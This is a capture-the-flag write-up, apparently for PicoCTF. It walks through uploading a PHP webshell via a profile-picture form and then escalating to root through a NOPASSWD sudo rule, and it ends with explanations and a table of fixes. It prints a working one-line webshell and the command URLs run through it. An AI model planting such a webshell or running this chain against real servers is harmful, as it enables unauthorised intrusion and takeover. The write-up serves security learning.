# File Upload + Privilege Escalation — PicoCTF

## Info
- **Platform** : PicoCTF
- **Category** : Web Exploitation + Privilege Escalation
- **Vulnerabilities** : Unrestricted File Upload, Misconfigured sudo
- **Date** : 2026-06-20

## Description
A website allowed users to upload a profile picture.
The upload functionality did not verify the actual file type,
allowing upload of a PHP webshell. Combined with a misconfigured
sudo policy, this led to full root access.

## Steps

### 1. Create the PHP webshell
```php
<?php system($_GET["cmd"]); ?>
```
Saved as `shell.php`.

### 2. Upload the webshell
Uploaded `shell.php` through the profile picture upload feature.
The file was stored at `/uploads/shell.php`.

### 3. Verify Remote Code Execution
Accessed in browser : http://site.com/uploads/shell.php?cmd=id
Result : uid=33(www-data) gid=33(www-data) groups=33(www-data)
RCE confirmed as `www-data`.

### 4. Check sudo privileges
http://site.com/uploads/shell.php?cmd=sudo -l
Result :
User www-data may run the following commands:

(ALL) NOPASSWD: ALL
`www-data` can run any command as root without a password.

### 5. List files in /root
http://site.com/uploads/shell.php?cmd=sudo ls /root
Result : `flag.txt`

### 6. Read the flag
http://site.com/uploads/shell.php?cmd=sudo cat /root/flag.txt
Result : `picoCTF{...}` ✓

## Vulnerability Chain
Unrestricted File Upload

↓

PHP Webshell executed by server

↓

RCE as www-data

↓

Misconfigured sudo (NOPASSWD: ALL)

↓

Root access → Flag

## Explanation

### File Upload vulnerability
The server accepted any file type without checking its real
content. A properly secured server should verify both the
file extension AND the actual file content (magic bytes).

### Sudo misconfiguration
`www-data` had `(ALL) NOPASSWD: ALL` which means it could run
any command as root without a password. This is extremely
dangerous for a web server user.

### The `id` command
Returns the current user identity :
- `uid=0(root)` → you are root
- `uid=33(www-data)` → you are the web server user (limited)

### sudo -l
Lists what the current user can run with sudo.
Always run this after getting a shell — it is the fastest
path to privilege escalation in CTF challenges.

## What I learned
- How to create and upload a PHP webshell
- How RCE works through a malicious uploaded file
- How to use `id` to identify current user on a system
- How to check sudo privileges with `sudo -l`
- How to chain two vulnerabilities to reach root

## How to fix it
| Vulnerability | Fix |
|---|---|
| Unrestricted upload | Verify file extension AND magic bytes |
| PHP executed in uploads | Disable PHP execution in uploads folder |
| sudo NOPASSWD ALL | Never give full sudo to a web server user |
| Flag readable by root only | Apply least privilege principle |

## Tools used
- Web browser
- PHP webshell
- Linux commands : `id`, `sudo -l`, `ls`, `cat`
